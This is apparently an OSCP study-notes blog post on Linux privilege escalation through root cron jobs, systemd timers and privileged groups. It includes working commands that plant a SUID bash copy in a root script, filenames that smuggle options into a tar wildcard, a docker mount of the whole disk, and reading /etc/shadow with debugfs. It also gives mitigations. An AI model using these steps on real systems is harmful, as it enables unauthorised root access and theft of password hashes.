---
lang: en
title: "Linux scheduled tasks and privileged groups"
date: 2026-12-27 10:40:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, linux, privilege-escalation, cron, groups]
description: "Find what root runs on its own, check whether you can change it, and know the groups that are worth root."
---

## When to use this

When `sudo -l` and the SUID binaries gave nothing. The question becomes: what does root run without anyone asking, and can I change part of it?

## Quick commands

```bash
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ls -la /etc/cron.hourly /etc/cron.daily /var/spool/cron/crontabs 2>/dev/null
systemctl list-timers --all
./pspy64 -pf -i 1000
```

`pspy` shows processes started by other users, without being root. Leave it running for a few minutes: it reveals tasks that no readable file mentions.

Then look for what your groups can write to:

```bash
id
for g in $(id -Gn); do find / -group "$g" -perm -g=w ! -type l -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null; done
```

## How it works

### Four ways to influence a root task

| What you can change | Result |
|---|---|
| the script itself | your line runs at the next execution |
| its folder | the script can be replaced |
| a file or module it loads | same effect, less visible |
| the files it handles with `*` | names become options |

`namei -l` shows the rights at each level of the path. In a lab, for a script that you can modify:

```bash
namei -l /opt/scripts/backup.sh
cp -p /opt/scripts/backup.sh /tmp/backup.orig
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/scripts/backup.sh
/tmp/rootbash -p
```

Restore the script from the copy right after, and delete `/tmp/rootbash`.

### File names that become options

With `cd /var/www/uploads && tar czf /backup/site.tgz *`, the shell replaces `*` with the names of the files before starting `tar`. A file called `--checkpoint=1` is then read as an option:

```bash
cd /var/www/uploads
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > run.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh run.sh'
```

This only works with `*` alone: with `./*` or a full path, the names no longer start with a dash.

### Groups that are worth root

| Group | Why |
|---|---|
| `sudo`, `wheel` | administration, with the user's password |
| `docker` | start a container that mounts the whole disk |
| `lxd`, `incus` | same idea, with a privileged container |
| `disk` | direct reading of the disk, without file permissions |
| `shadow` | reading of password hashes |
| `adm` | reading of logs, which sometimes contain secrets |

For `docker`:

```bash
docker run --rm -it -v /:/mnt alpine chroot /mnt sh
```

For `disk`, find the partition, then read a file with `cat /etc/shadow` in `debugfs`:

```bash
df -h /
debugfs /dev/sda1
```

## Common mistakes

- **Watching for too short a time.** Many tasks run every five minutes, or every hour.
- **Forgetting systemd timers.** They have replaced cron for a large part of the system.
- **A file with Windows line endings.** The script fails on `/bin/bash^M`. Convert it with `dos2unix`.
- **A new group not taken into account.** It only appears at the next login, or with `newgrp`.
- **`/tmp` mounted with `nosuid`.** The copied Bash gives nothing. Choose another folder.

## Detection and mitigation

- Root scripts and **all their parent folders** must belong to root and be writable only by root.
- In scripts, use full paths and `./*`, or `--` before the list of files.
- Treat `docker`, `lxd` and `disk` as administrator access. Prefer rootless containers.
- Watch changes in `/etc/cron*`, `/etc/systemd/system` and the scripts called there with auditd or a file integrity tool.

## References

- [pspy](https://github.com/DominicBreuker/pspy)
- [Docker: attack surface of the daemon](https://docs.docker.com/engine/security/#docker-daemon-attack-surface)
- [MITRE ATT&CK T1053: Scheduled Task/Job](https://attack.mitre.org/techniques/T1053/)
